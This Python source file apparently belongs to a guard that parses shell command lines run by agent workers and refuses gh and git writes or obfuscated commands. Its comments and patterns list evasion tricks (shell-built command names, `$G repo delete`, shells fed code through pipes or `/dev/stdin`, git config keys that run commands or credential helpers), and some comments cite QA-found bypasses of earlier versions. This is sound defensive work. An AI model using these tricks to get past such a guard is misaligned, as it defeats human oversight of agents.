        for at, word in enumerate(words[1:-1], 1):
            runs = program_of(word) == "gh" and words[at + 1] in GH_GROUPS
            if runs and (reason := gh_command(words[at + 1 :], own)):
                return reason
        for word in words[1:]:
            if not GH_NAMED.search(word):
                continue
            for found in GH_IN_CODE.finditer(GH_CODE_MARKS.sub(" ", word)):
                said = found.group(1).split()
                path, _ = gh_path(said)
                plain = all(GH_PLAIN_WORD.fullmatch(part) for part in path[:2])
                if path and path[0] in GH_GROUPS and plain and (reason := gh_command(said, own)):
                    return reason  # (Not `/gh pr view/` in awk: a regex, no command.)
        return None
    finally:
        GH_STANDING.reset(routed)


def git_code_words(words: list[str]) -> list[str]:
    """git's words that may hold a command it runs: all but its name, `git grep`'s, and the
    text of a message or of what log searches for (GIT_TEXT_LONG, GIT_TEXT_SHORT)."""
    kept: list[str] = []
    at, command = 1, None
    while at < len(words):
        word = words[at]
        at += 1
        if command is None and word in GIT_VALUED:
            kept += words[at : at + 1]  # (`-c core.pager=…`: its value.)
            at += 1
            continue
        if command is None and not word.startswith("-"):
            command = word
            if command == "grep":
                break
            continue
        if word.startswith("--"):
            name, equals, _ = word.partition("=")
            if name in GIT_TEXT_LONG:
                at += not equals
                continue
        elif word.startswith("-") and len(word) > 1:
            letters = word[1:]
            text = next((i for i, letter in enumerate(letters) if letter in GIT_TEXT_SHORT), None)
            if text is not None:
                at += text == len(letters) - 1  # (`-am <message>`; `-m<message>`.)
                continue
        kept.append(word)
    return kept


# A variable's value that is one plain word (no space, expansion or glob), and where one is read.
PLAIN_VALUE = re.compile(r"[A-Za-z0-9_./:@%+,=~-]+")
TOOL_WORDS = re.compile(r"[A-Za-z0-9_./:@%+,=-]+(?:[ \t]+[A-Za-z0-9_./:@%+,=-]+)*")
VARIABLE_USE = re.compile(r"\$(?:\{([A-Za-z_]\w*)\}|([A-Za-z_]\w*))")


def settled(words: list[str], known: dict[str, str]) -> list[str]:
    """Words with the variables `known` holds put in (a word with another left as it is)."""
    out = []
    for word in words:
        if "$" in word:
            put = VARIABLE_USE.sub(lambda m: known.get(m[1] or m[2], m[0]), word)
            if not UNSETTLED.search(put):
                word = put
        out.append(word)
    return out


@functools.lru_cache(maxsize=16)
def said_commands(command: str) -> tuple[tuple[str, ...], ...] | None:
    """Each simple command of a line (shell_commands' order, its redirections dropped) with each
    word that is a substitution, alone or after a word's start (`--body=`, `body=`), as the line
    writes it read by said_word: a comment's words written out as `"$(cat <<'EOF'` … `EOF` `)"`
    (Said), or one shells read apart (Unpaired). The substitutions' text as written, a backslash
    ending a line kept; where the line reads them otherwise (a backslash between `$` and `(`),
    none is Said. None where the line doesn't parse."""
    parsed = shell_commands(command, True)
    if parsed is None:
        return None
    unheredoc, _ = without_heredocs(command)
    kept = without_comments(unheredoc)
    written = without_substitutions(kept)[1]
    if len(written) != len(without_substitutions(kept.replace("\\\n", ""))[1]):
        written = []
    found, at = [], 0
    for _, words in parsed[0]:
        said = []
        for word in words:
            made = word.count(MADE_UP)
            alone = made == 1 and word.endswith(MADE_UP)
            if alone and not isinstance(word, (Splitting, Redirecting)):
                text = written[at] if at < len(written) else None
                said.append(said_word(word[:-1], text))
            else:
                said.append(word)
            at += made
        found.append(tuple(redirection_free(said)))
    return tuple(found)


# A redirection a comment's gh command may have: its output's and its errors' (`> log`, `2>&1`,
# `&> /dev/null`); any other (its input, another descriptor) refuses it (gh_standing).
OUTPUT_ONLY = frozenset({"", "1", "2"})
# A compound command a pipe or a redirection may give input to, which gh in it reads.
COMPOUNDS = frozenset({"{", "(", "while", "until", "for", "if", "case", "select", "}", "done",
                       "fi", "esac", ")"})  # fmt: skip


def gh_standing(command: str, index: int) -> str:
    """Why the gh command at `index` of a line (shell_commands' order) doesn't stand as a command
    of its own, as a comment's, review's or approval's card needs (RC6-1): WORDS_UNSAID when
    something gives it input (a pipe into it, a redirection of its input or of a descriptor but
    its output's and errors': line_standing), or anything does to every gh command of the line;
    WORDS_ALONE when it isn't the line's last command with only a `cd … &&` before it (0.1.75,
    QA's M2: any command before it may change which program its gh or a cat runs), or its own
    words set PATH (programs_changed); "" when it stands so."""
    reason, given, size, changed, alone = line_standing(command)
    if reason:
        return reason
    if index in given or index >= size:
        return WORDS_UNSAID
    return WORDS_ALONE if index in changed or index not in alone else ""


# What may change which program a name runs (0.1.75, QA's RC1-3 of 0.1.74), for the commands after
# it in a line, or (set on it: `PATH=… gh`, `env PATH=… gh`) its own: PATH, zsh's path (or one of
# its elements) and its commands table, set; hash given a name's path; a builtin loaded (enable);
# a script sourced or evaluated, which may do either.
PROGRAMS_SET = re.compile(r"(?:PATH|path(?:\[[^\]]*\])?|commands\[[^\]]*\])\+?=")
PROGRAMS_LOADED = frozenset({"enable", "source", ".", "eval"})


def programs_changed(words: Sequence[str]) -> str:
    """Whether a simple command may change which program a name runs: "line" for the commands
    after it, "own" for its own (a PATH set on it, or given env with it), "" for neither."""
    name, after = command_name(list(words))  # (`after`: where its arguments start.)
    while name in {"builtin", "command"} and after < len(words):
        name, after = words[after], after + 1
    leading, arguments = words[: after - 1] if name else words[:after], list(words[after:])
    if any(PROGRAMS_SET.match(word) for word in leading):
        return "line" if not name else "own"
    if PROGRAMS_SET.match(name):
        return "line"  # (zsh's `path=(./bin $path)`: read as a word before a group.)
    if name in SETS_NAMES and any(PROGRAMS_SET.match(word) for word in arguments):
        return "line"
    if name == "env" and any(PROGRAMS_SET.match(word) for word in arguments):
        return "own"
    if name in PROGRAMS_LOADED or (name == "hash" and arguments not in ([], ["-r"])):
        return "line"
    return ""


@functools.lru_cache(maxsize=16)
def line_standing(command: str) -> tuple[str, frozenset[int], int, frozenset[int], frozenset[int]]:
    """gh_standing's reading of a line, once: why no gh command of it stands as its own (a pipe
    or a redirection into a group or loop of it, a function or an alias it defines, which may
    stand for gh or run it with other words, a backslash ending a line in single quotes, which
    the floor's words join: not what's posted; or ""), the commands given input of their own,
    how many commands it has, those whose programs may be others (programs_changed: after a
    command that changes which program a name runs, or one that does so for its own), and the
    one that stands alone: the last, with only a `cd …` before it and `&&` between (alone_at)."""
    parsed = shell_commands(command, True)
    if parsed is None or quoted_continuation(command):
        return WORDS_UNSAID, frozenset(), 0, frozenset(), frozenset()
    given_at: set[int] = set()
    changed_at: set[int] = set()
    changed = False
    # (The command before, and what it was read for: same_words.)
    before: tuple[str, list[str], bool, str] | None = None
    for at, (joiner, words) in enumerate(parsed[0]):
        if (
            before
            and before[1]
            and words
            and words[0] is before[1][0]
            and joiner == before[0]
            and same_words(words, before[1])
        ):
            _, _, taken, change = before
        else:
            piped = "|" in joiner.replace("||", "")
            if (
                "()" in joiner.replace(" ", "")
                or words[:1] == ["function"]
                or defined_values(words)
            ):
                return WORDS_UNSAID, frozenset(), 0, frozenset(), frozenset()  # (Functions: RC6-3.)
            given = any(input_given(word) for word in words if isinstance(word, Redirecting))
            if (given or piped) and (not words or words[0] in COMPOUNDS or ")" in joiner):
                return WORDS_UNSAID, frozenset(), 0, frozenset(), frozenset()
            taken, change = given or piped, programs_changed(words)
            before = (joiner, words, taken, change)
        if taken:
            given_at.add(at)
        if changed or change == "own":
            changed_at.add(at)
        changed = changed or change == "line"
    return "", frozenset(given_at), len(parsed[0]), frozenset(changed_at), alone_at(parsed[0])


def alone_at(commands: list[tuple[str, list[str]]]) -> frozenset[int]:
    """The command of a line that stands alone (0.1.75, QA's M2): its last with words, every one
    before it a `cd` its words make nothing in (no substitution), each joined to the next by
    `&&`; none when another runs before or after it."""
    full = [at for at, (_, words) in enumerate(commands) if words]
    if not full:
        return frozenset()
    *before, last = full
    for at in before:
        words = commands[at][1]
        if words[0] != "cd" or any(MADE_UP in word for word in words):
            return frozenset()
    if any(commands[at][0].strip() != "&&" for at in full[1:]):
        return frozenset()
    return frozenset({last})


def input_given(word: Redirecting) -> bool:
    """Whether a redirection gives a command input, or any descriptor but its output and errors
    (`< note.md`, `<<<`, `3<<'EOF'`, `0>&3`, zsh's `{fd}<`; not `> log`, `2>&1`, `>&2`)."""
    prefix, operator = word[: word.at], word[word.at :]
    fd = prefix if prefix.isdigit() or prefix[:1] == "{" else ""
    return "<" in operator or fd not in OUTPUT_ONLY


def quoted_continuation(command: str) -> bool:
    """Whether a backslash ends a line in single quotes in a line (kept there by the shell; the
    floor's reading joins the lines)."""
    if "\\\n" not in command:
        return False
    at = 0
    while stop := QUOTE_STOPS.search(command, at):
        at = stop.start()
        char = command[at]
        if char == "\\":
            at += 2
        elif char == "'":
            end = command.find("'", at + 1)
            if end < 0:
                return False
            if "\\\n" in command[at:end]:
                return True
            at = end + 1
        else:
            at = double_quote_end(command, at + 1)
            if at < 0:
                return False
    return False


QUOTE_STOPS = re.compile(r"[\\'\"]")


def mentions_left(command: str) -> dict[str, int] | None:
    """How often a line names each variable where it may set it: not as `$NAME`, nor where none can
    be set (placed); None where it may set any without naming it."""
    places = placed(command)
    if places is None:
        return None
    every, read = named(command)
    return {at: times - read.get(at, 0) - places.get(at, 0) for at, times in every.items()}


def plain_names(
    command: str, commands: Iterable[tuple[str, list[str]]]
) -> tuple[set[str], set[str] | None]:
    """The variables a line sets to plain values alone (PLAIN_VALUE), and those it may set to any
    other, whatever the way (`id=1; id="1 -X DELETE"`, `read id`, `id=(1 -X)`): None, any."""
    left = mentions_left(command)
    if left is None:
        return set(), None
    times: collections.Counter[str] = collections.Counter()
    for _, words in commands:
        rest = unwrapped(words)[0]
        if words[:1] == ["for"] and words[2:3] == ["in"]:
            times[words[1]] += all(map(PLAIN_VALUE.fullmatch, words[3:]))
        elif words and not rest:
            plain = assigned(words).items()
            times.update(name for name, value in plain if PLAIN_VALUE.fullmatch(value))
        elif rest[:1] == ["export"]:  # (`export R`: as it was.)
            times.update(word for word in rest[1:] if word.isidentifier())
    return {at for at in times if left.get(at) == times[at]}, {
        at for at, count in left.items() if count != times[at]
    }


def gh_refusal(
    command: str, own: frozenset[str], depth: int = 0, known: dict[str, str] | None = None
) -> str | None:
    """Why a line that names gh may not run (gh_command), read as the shell splits it: each
    simple command that runs gh (past `env`, `nice`, `xargs`…; one whose words run gh after
    them, as `uv run gh …`), and what it runs in turn (`sh -c`, `eval`, substitutions). A line
    that can't be read, or makes up the name of a command gh's words follow (`$G repo …`), or
    feeds a shell a script, is refused. A variable the line set to a plain value (one word, no
    expansion: `R=o/r; gh api repos/$R`) is read as that value (`known`: those set before)."""
    known = dict(known or {})
    if depth > MOST_NESTED:
        return TOO_COMPLEX
    try:
        parsed = shell_commands(command)
    except TooComplexError:
        return TOO_COMPLEX
    if parsed is None:
        return GH_UNCHECKED
    commands, inside = parsed
    unquoted = squashed(command)
    movers = bool(GH_MOVERS.search(unquoted))
    settings = functools.cache(lambda: plain_names(command, commands))  # (Once, where one may be.)
    if known:
        _, other = settings()
        known = {} if other is None else {k: v for k, v in known.items() if k not in other}
    said = None
    before = None  # (The command before, when it only set variables to plain words.)
    for index, (_, words) in enumerate(commands):
        if before and words and words[0] is before[0] and same_words(words, before):
            continue  # (Set again, as known and its code read already.)
        before = None
        if inside and any(MADE_UP in word for word in words):
            said = said or said_commands(command)
            words = list(said[index]) if said else words  # (RC6-1: `"$(cat <<'EOF'` … `)"`.)
        if words[:1] == ["for"] and words[2:3] == ["in"]:
            known.pop(words[1], None)
            if all(map(PLAIN_VALUE.fullmatch, words[3:])) and words[1] in settings()[0]:
                known[words[1]] = words[3] if words[3:] else ""  # (`for j in 1 2; do … $j`.)
            continue
        rest, xargs = unwrapped(words)
        if not rest:
            for name, value in assigned(words).items():
                known.pop(name, None)
                if PLAIN_VALUE.fullmatch(value) and name in settings()[0]:
                    known[name] = value
            for text in defined_values(words):  # (`functions[f]='gh …'`: RC6-3.)
                if reason := gh_refusal(text, own, depth + 1, known):
                    return reason
            before = None if any(MADE_UP in word for word in words) else words
            continue
        name = program_of(rest[0])
        with gh_runs_in_own(words, rest, movers):  # (`env -C ../owner gh …`: QA's G-1, N-1.)
            if name == "gh":
                given = GH_STANDING.set(
                    (lambda at=index: gh_standing(command, at))
                    if depth == 0 and not xargs
                    else (lambda: WORDS_UNSAID)  # (Run by xargs, a shell's `-c`, eval, `$(…)`.)
                )
                try:
                    reason = gh_command(settled(rest[1:], known), own)
                finally:
                    GH_STANDING.reset(given)
                if reason:
                    return reason
            elif UNSETTLED.search(rest[0]) and rest[1:2] and rest[1] in GH_GROUPS:
                return GH_UNCHECKED  # (`$G repo delete`, `$(echo gh) repo delete`.)
            elif name == "git" and (reason := gh_inside(["git", *git_code_words(rest)], own)):
                return reason  # (`git rebase -x 'gh …'`, `git -c core.pager='gh …' log`.)
            elif name not in GH_TEXT and (reason := gh_inside(rest, own)):
                return reason
            _, script = code_of(rest, False, xargs)
            for text in [*([] if script is None else [script]), *inner_scripts(words)]:
                if reason := gh_refusal(text, own, depth + 1, known):
                    return reason
    for body in inside:
        if reason := gh_refusal(body, own, depth + 1, known):
            return reason
    # (An alias it makes, a script it feeds a shell: not read here. The line as written too: its
    # squashed words are lower case, where BASH_ALIASES is not, 0.1.75 RC1-4.)
    if depth == 0 and (aliases_named(unquoted) or aliases_named(command) or feeds_shell(command)):
        return GH_UNCHECKED
    return None


# What the floor can't read (0.1.61), refused for every worker whatever the line names: a
# command whose name the shell makes as it runs (`g${X}it`, `$'\x67'it`, `{git,}`, a glob), gh or
# git copied, linked, or found under another name (by its file), a command on a PATH the line
# makes that can't be read, a shell fed code (a pipe, a heredoc, a process substitution), and
# git configuration that runs a command (hooks, a `!` alias, a pager, an ssh command…).
UNREAD_NAME = (
    "a command whose name the shell makes as it runs (an expansion, a quote or a glob in it)"
)
GH_COPIED = "copying or linking gh or git (run them by their own names)"
GH_RENAMED = "git under another name (run it as git)"
MAYBE_TOOL = (
    "a command that may be git or gh under a name the floor can't read, given words that push or "
    "write to GitHub (run git or gh by its own name)"
)
FED_UNREAD = (
    "a shell fed code the floor can't read (from a pipe, a heredoc or a substitution), in a line "
    "that names gh, a push, git's configuration or a credential, or decodes what the shell runs: "
    "run those commands themselves, plainly"
)
GIT_RUNS = "git configuration that runs a command ({key}): what it runs can't be read"
# What `$((…))` stood for (its body as without_substitutions gives it): arithmetic, which bash
# never runs as a command (`$((cmd) )`, a space before its last `)`, is a substitution).
ARITHMETIC = re.compile(r"\([^;\n`]*\)", re.DOTALL)
# What ends a case's branch: the next words are its next patterns.
CASE_ENDS = (";;", ";&")
# How many of the names a command's name may be with its variables' values are read, at most.
MOST_NAMES = 32
# A command's name that is a variable's value only (`$PY`, `${PY}`).
VARIABLE_NAME = re.compile(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?")
# A name's part the shell makes into another word: a brace expansion, a glob.
MADE_BRACES = re.compile(r"\{[^{}]*(?:,|\.\.)[^{}]*\}")
MADE_GLOB = re.compile(r"[*?]|\[.+\]")
# Programs that run the command a word of theirs names: after these words (`uv run X`,
# `find … -exec X`), or as their first word that is not an option (`npx X`).
COMMAND_RUNNERS = {
    "uv": {"run"}, "poetry": {"run"}, "pdm": {"run"}, "pipx": {"run"}, "hatch": {"run"},
    "rye": {"run"}, "pnpm": {"exec", "dlx"}, "yarn": {"exec", "dlx"}, "bun": {"x"},
    "npm": {"exec"}, "find": {"-exec", "-execdir", "-ok", "-okdir"},
}  # fmt: skip
RUN_FIRST = frozenset({"npx", "bunx", "pnpx", "uvx"})
RUN_VALUED = frozenset({"--from", "--with", "--with-requirements", "--with-editable", "-p",
                        "--python", "--package", "--index", "--index-url", "--extra-index-url",
                        "-c", "--call"})  # fmt: skip
# A command's name that only a variable or a substitution makes (`$P`, `"$PY"`, `$(which x)`):
# a program the line or an earlier one chose, read by what it is given (maybe_tool).
NAME_VARIABLE = re.compile(r"\$\{?(?:[A-Za-z_]\w*|[0-9@*#?])\}?|\x00|\$\x01\w+")
# gh's commands that write, by group (what a program that may be gh is not let run).
GH_WRITES = {
    "pr": {"create", "new", "merge", "close", "reopen", "edit", "comment", "review", "ready",
           "lock", "unlock", "update-branch", "revert"},
    "issue": {"create", "new", "edit", "close", "reopen", "comment", "delete", "transfer", "pin",
              "unpin", "lock", "unlock", "develop"},
    "repo": {"create", "new", "delete", "edit", "rename", "archive", "unarchive", "fork", "sync",
             "deploy-key", "autolink"},
    "release": {"create", "new", "edit", "delete", "delete-asset", "upload"},
    "run": {"rerun", "cancel", "delete"}, "workflow": {"run", "enable", "disable"},
    "secret": {"set", "delete", "remove"}, "variable": {"set", "delete", "remove"},
    "label": {"create", "edit", "delete", "clone"}, "cache": {"delete"},
    "gist": {"create", "new", "edit", "delete", "rename"},
    "auth": {"login", "logout", "refresh", "setup-git", "switch", "token"},
    "config": {"set", "clear-cache"}, "alias": {"set", "delete", "import"},
    "extension": {"install", "remove", "upgrade", "create", "exec"},
    "codespace": {"create", "delete", "edit", "rebuild", "stop", "ssh", "cp"},
    "project": {"create", "delete", "edit", "close", "copy", "link", "unlink", "mark-template",
                "item-add", "item-archive", "item-create", "item-delete", "item-edit",
                "field-create", "field-delete"},
    "ssh-key": {"add", "delete"}, "gpg-key": {"add", "delete"}, "agent-task": {"create"},
}  # fmt: skip
# A package manager's commands, which a split name's next word may be (`$PKG install`, `$PM add`,
# `$PM run build`) without its program being gh's group (0.1.77, R15: maybe_tool read them as gh
# extension's or ssh-key's).
PACKAGE_VERBS = frozenset(
    {"install", "uninstall", "add", "remove", "upgrade", "update", "run", "exec"}
)
# A git configuration key given with `-c` (`core.pager=…`).
GIT_KEY = re.compile(r"[A-Za-z][\w-]*(?:\.[^=\s]+)+")
# Options of git or gh that take the word after them (skipped to find their command).
TOOL_VALUED = GIT_VALUED | {"-R", "--repo", "--hostname"}
# Programs that only print or search text, and those that only show what they are piped.
TEXT_ONLY = frozenset({"echo", "printf", "grep", "egrep", "fgrep", "rg", "ag", "ack"})
TEXT_SINKS = frozenset({
    "head", "tail", "less", "more", "wc", "sort", "uniq", "cut", "grep", "egrep", "fgrep", "rg",
    "cat", "jq", "column", "fold", "fmt", "nl",
})  # fmt: skip
# Programs that copy or link a file, and what looks up where gh or git is.
TOOL_COPIERS = frozenset({"cp", "ln", "install", "mv", "rsync", "ditto", "scp", "dd", "tar", "cpio",
                     "pax", "cat", "gcp", "gln", "ginstall", "gmv"})  # fmt: skip
GH_LOOKUP = re.compile(
    r"(?:\bcommand\s+-[vV]|\bwhich|\btype\s+-[a-zA-Z]+|\bwhereis|\bwhere|\brealpath|\breadlink"
    r"(?:\s+-\w+)?|\bbrew\s+--prefix)\s+(?:-\S+\s+)*(?:gh|git)\b"
)
# A shell's names, for a first look before feeds_shell reads a line; and a coprocess, which may be
# one whatever names it (`coproc $SHELL`: QA's E-4r on 0.1.81 RC4); a shell by a versioned name
# (`bash5`, VERSIONED_SHELL), `.`, and a device's path (QA's E-4r2 on RC5: `. /dev/./stdin`).
FED_NAMED = re.compile(
    r"\b(?:" + "|".join(sorted(FED_SHELLS)) + r")(?:[-_.]?\d[\w.+-]*)?\b|\b(?:source|coproc)\b"
    r"|<\(|=\(|/dev/(?!null\b)|/proc/|(?:^|[\s;&|({`])\.[ \t]"
)
# (What FED_NAMED needs one of: a shell's name holds "sh", but these.)
FED_PIECES = ("sh", *sorted(n for n in FED_SHELLS if "sh" not in n), "source", "coproc", "<(",
              "=(", "/dev/", "/proc/", ". ", ".\t")  # fmt: skip


def fed_named(text: str) -> bool:
    """Whether a text names a shell, `source`, a process substitution or the input's device
    (FED_NAMED), read only where it holds one of their pieces."""
    return any(piece in text for piece in FED_PIECES) and FED_NAMED.search(text) is not None


# bash's builtins and keywords: never looked up on the PATH.
BUILTINS = frozenset({
    ".", ":", "[", "[[", "alias", "bg", "bind", "break", "builtin", "caller", "cd", "command",
    "compgen", "complete", "continue", "declare", "dirs", "disown", "echo", "enable", "eval",
    "exec", "exit", "export", "false", "fc", "fg", "getopts", "hash", "help", "history", "jobs",
    "kill", "let", "local", "logout", "popd", "printf", "pushd", "pwd", "read", "readonly",
    "return", "set", "shift", "shopt", "source", "suspend", "test", "times", "trap", "true",
    "type", "typeset", "ulimit", "umask", "unalias", "unset", "wait", *KEYWORDS,
})  # fmt: skip
# Where git runs a command, or code of a file, from its configuration or its variables.
GIT_RUN_KEYS = re.compile(
    r"(?:core\.(?:pager|editor|sshcommand|askpass|gitproxy|fsmonitor)|pager\..+|"
    r"sequence\.editor|diff\.external|diff\..+\.(?:command|textconv)|"
    r"(?:diff|merge)tool\..+\.(?:cmd|path)|merge\..+\.driver|filter\..+\.(?:clean|smudge|"
    r"process)|credential\.(?:.+\.)?helper|gpg\.(?:.+\.)?program|sendemail\.(?:tocmd|cccmd|"
    r"smtpserver)|browser\..+\.(?:cmd|path)|web\.browser|man\..+\.(?:cmd|path)|"
    r"remote\..+\.(?:uploadpack|receivepack)|uploadpack\.packobjectshook|alias\..+|"
    r"submodule\..+\.update)"
)
GIT_FILE_KEYS = re.compile(
    r"core\.hookspath|include\.path|includeif\..+\.path|init\.templatedir|protocol\.(?:ext\.)?allow"
)
GIT_RUN_VARIABLES = frozenset({"GIT_SSH", "GIT_SSH_COMMAND", "GIT_PAGER", "PAGER", "GIT_EDITOR",
                               "EDITOR", "VISUAL", "GIT_SEQUENCE_EDITOR", "GIT_EXTERNAL_DIFF",
                               "GIT_ASKPASS", "SSH_ASKPASS", "GIT_PROXY_COMMAND"})  # fmt: skip
# Editors git runs for this one command (a rebase's todo, a commit's message): read as a line.
GIT_EDITORS = frozenset({"GIT_EDITOR", "GIT_SEQUENCE_EDITOR", "EDITOR", "VISUAL"})
GIT_FILE_VARIABLES = frozenset({"GIT_EXEC_PATH", "GIT_TEMPLATE_DIR", "GIT_CONFIG_GLOBAL",
                                "GIT_CONFIG_SYSTEM", "GIT_CONFIG", "GIT_CONFIG_PARAMETERS",
                                "GIT_CONFIG_COUNT"})  # fmt: skip
# What git may run of its configuration: one of these programs, given plain words.
GIT_PLAIN_RUNS = frozenset({"cat", "less", "more", "most", "head", "tail", "true", "false", ":",
                            "vi", "vim", "nvim", "nano", "emacs", "code", "subl", "ssh", "delta",
                            "diff-so-fancy", "bat", "sed", "ed"})  # fmt: skip
GIT_HELPERS = frozenset({"", "store", "cache", "osxkeychain", "manager", "manager-core",
                         "libsecret", "wincred"})  # fmt: skip
GIT_CONFIG_VALUED = frozenset({"-f", "--file", "--blob", "--type", "-t", "--default",
                               "--comment", "--value"})  # fmt: skip
GIT_CONFIG_READS = frozenset({"--get", "--get-all", "--get-regexp", "--get-urlmatch", "--list",
                              "-l", "--unset", "--unset-all", "--rename-section",
                              "--remove-section", "--get-color", "--get-colorbool"})  # fmt: skip
GIT_CONFIG_COMMANDS = frozenset({"list", "get", "unset", "rename-section", "remove-section"})


def made_up(name: str) -> bool:
    """Whether the shell makes a command's name (past its folder: `$VENV/bin/python` is read)
    out of what it is given: a variable, a substitution, `$'…'`, a brace expansion, a glob."""
    base = name.rsplit("/", 1)[-1]
    if base in {"[", "[["}:
        return False
    return bool(UNSETTLED.search(base) or MADE_BRACES.search(base) or MADE_GLOB.search(base))


@functools.lru_cache(maxsize=64)
def case_ends(joiner: str) -> bool:
    """Whether what joins a command to the one before ends a case's patterns (CASE_ENDS: `;;`…),
    asked once a joiner (a line of thousands of commands, 0.1.76)."""
    return any(end in joiner for end in CASE_ENDS)


@functools.lru_cache(maxsize=64)
def line_commands(command: str) -> tuple[tuple[tuple[str, ...], tuple[str, ...]], ...]:
    """Each simple command a line runs, in order: its words, and what it runs past `env`,
    `nice`, `xargs`… (unwrapped); and those it runs in turn (`sh -c`, `eval`, `$(…)`),
    MOST_NESTED deep (TooComplexError past that). A part that does not parse (an unclosed
    quote: the shell runs none of it) has none."""
    found: list[tuple[tuple[str, ...], tuple[str, ...]]] = []

    def walk(text: str, depth: int) -> None:
        if depth > MOST_NESTED:
            raise TooComplexError
        parsed = shell_commands(marked(text))
        if parsed is None:
            return
        commands, inside = parsed
        patterns = False
        # (The command before: its words, what it runs, its scripts, whether a case: same_words.)
        before: tuple[list[str], tuple[tuple[str, ...], tuple[str, ...]], list[str], bool]
        before = ([], ((), ()), [], False)
        for joiner, words in commands:
            # (A case's patterns, `;; *)`, `a|b)`: what the commands after `)` run is read.)
            patterns = case_ends(joiner) or (patterns and joiner == "|")
            if patterns:
                continue
            was = before[0]
            if not (was and words and words[0] is was[0] and same_words(words, was)):
                rest, xargs = unwrapped(words)
                _, script = code_of(rest, False, xargs)
                scripts = [*([] if script is None else [script]), *inner_scripts(words)]
                before = (words, (tuple(words), tuple(rest)), scripts, rest[:1] == ["case"])
            _, ran, scripts, patterns = before
            found.append(ran)
            for inner in scripts:
                walk(inner, depth + 1)
        for body in inside:
            if ARITHMETIC.fullmatch(body):  # (`$((17*23))`: no command; `$(…)` in it runs.)
                for inner in without_substitutions(body[1:-1])[1]:
                    walk(inner, depth + 1)
                continue
            walk(body, depth + 1)

    walk(command, 0)
    return tuple(found)


def names_unread(
    commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]],
    check: Callable[[str], str | None] | None = None,
) -> str | None:
    """Why a command's name, or one a program runs (`uv run X`, `find -exec X`), may not run:
    a name the shell makes of quotes, braces, a glob, `$'…'` or a variable in a word
    (`g${X}it`) is refused; one a variable or a substitution makes whole (`$P`, `"$(which
    python3)"`) is that variable's plain values when the line set them (`PY=…; $PY`, `for t in
    node npm; do $t`: but never git's or gh's), else read by what it is given (maybe_tool). A
    made-up word whose next words push or write to GitHub (`caffeinate $G push`) too."""
    known: dict[str, list[str]] = {}
    before = None
    reads = ToolReads()
    for words, rest in commands:
        if words is before:
            continue  # (The same again, line_commands' one entry: what it sets, set already.)
        before = words
        if words[:1] == ("for",) and words[2:3] == ("in",):
            values = list(words[3:])
            literal = all(not UNSETTLED.search(value) for value in values)
            known[words[1]] = values if literal else []
            continue
        program = program_of(rest[0]) if rest else ""
        if not rest or program in {"export", "declare", "typeset", "readonly"}:
            for name, value in assigned(words if not rest else rest[1:]).items():
                known[name] = [] if UNSETTLED.search(value) else [value]
            continue
        if "command" in words and any(
            a == "command" and b in {"-v", "-V"} for a, b in itertools.pairwise(words)
        ):
            continue  # (`command -v $X`: a lookup, nothing run.)
        reads.anew()
        if reason := name_refusal(rest[0], rest, known, check, reads, 1):
            return reason
        if program in TEXT_ONLY or program in {"gh", "git"}:
            continue  # (gh's and git's own words are read as theirs.)
        for at in runs_at(rest, program):
            if reason := name_refusal(rest[at], rest, known, check, reads, at + 1):
                return reason
        # (`caffeinate $G push`: a program a variable names; a word with no `$` or substitution
        # names none, so a command's words are looked through once first.)
        if not UNSETTLED.search("".join(rest[1:])):
            continue
        for at, word in enumerate(rest[1:], 1):
            if NAME_VARIABLE.fullmatch(word) and (
                reason := maybe_tool(rest, named=False, reads=reads, start=at + 1)
            ):
                return reason
    return None


# The words of a line names_unread hands gh's readers, or the floor (tool_named), whole, each a
# command's words past one a variable names, to its end: so many in all, at most (0.1.79: `rm -rf
# $a api $a api …`, each `api`'s words read whole by gh's reader, 55 s at 200,000 characters).
# Past them, the line is too complex to check.
MOST_TOOL_WORDS = 2 * MOST_TOKENS


@dataclass
class ToolReads:
    """What names_unread found already of a command's words: from each word maybe_tool read them
    from, as it read them (`found`), each read once (0.1.79: from each `$a` of `rm -rf $a $a …`
    the words after it were copied and read anew, 14.8 s at 200,000 characters), and where its
    last `push` is (`pushes`, -1 for none: a subtree's); and how many more of the line's words
    may be handed whole to gh's readers or the floor (`left`: MOST_TOOL_WORDS)."""

    found: dict[tuple[int, bool, bool], str | None] = field(default_factory=dict)
    pushes: int | None = None
    left: int = MOST_TOOL_WORDS

    def anew(self) -> None:
        """For a command's words: none read yet."""
        self.found, self.pushes = {}, None

    def handed(self, count: int) -> bool:
        """Whether so many more words may be read whole (MOST_TOOL_WORDS), counted."""
        self.left -= count
        return self.left >= 0


def name_refusal(
    name: str,
    words: Sequence[str],
    known: dict[str, list[str]],
    check: Callable[[str], str | None] | None,
    reads: ToolReads,
    start: int,
) -> str | None:
    """Why a command named so may not run with the words it is given (`words` from `start`:
    names_unread's command's own, never copied): one of variables the line set to literal values
    is read with them (with_values); as git or gh, the command they make is read whole
    (tool_named)."""
    if not made_up(name):
        return None
    if (programs := with_values(name, known)) is not None:
        if any(made_up(program) for program in programs):
            return UNREAD_NAME
        if any(program_of(program) in {"gh", "git"} for program in programs):
            if check is None:
                return UNREAD_NAME
            return tool_named(name, words[start:], known, check, reads)
        return None
    base = name.rsplit("/", 1)[-1]
    if not NAME_VARIABLE.fullmatch(base):
        return UNREAD_NAME
    # (Unquoted, it may be several words, gh's group too: `$G delete x` with G="gh repo".)
    split = isinstance(name, Splitting) and "/" not in name
    return maybe_tool(words, split, reads=reads, start=start)


def tool_named(
    name: str,
    given: Sequence[str],
    known: dict[str, list[str]],
    check: Callable[[str], str | None],
    reads: ToolReads,
) -> str | None:
    """A variable the line set to git or gh in plain words, a command's whole name (`G="git -c
    user.email=t@t"; $G commit -qm x`): the command its words make, read by the floor (check);
    refused where a value isn't plain words (the shell splits it otherwise than read)."""
    used = VARIABLE_USE.fullmatch(name)
    if not used or any(not TOOL_WORDS.fullmatch(value) for value in known[used[1] or used[2]]):
        return UNREAD_NAME
    for value in known[used[1] or used[2]]:
        words = value.split() if isinstance(name, Splitting) else [value]
        if program_of(words[0]) not in {"gh", "git"}:
            continue
        if not reads.handed(len(given)):
            return TOO_COMPLEX
        if reason := check(shlex.join([*words, *given])):
            return reason
    return None


def with_values(name: str, known: dict[str, list[str]]) -> list[str] | None:
    """The programs a command's name is with the values the line gave its variables (`$PY`,
    `/tmp/cc_$v` in `for v in a b`; unquoted, a value's first word: `C="docker compose"; $C`);
    None when one isn't known, or something else in it is made up."""
    used = [m[1] or m[2] for m in VARIABLE_USE.finditer(name)]
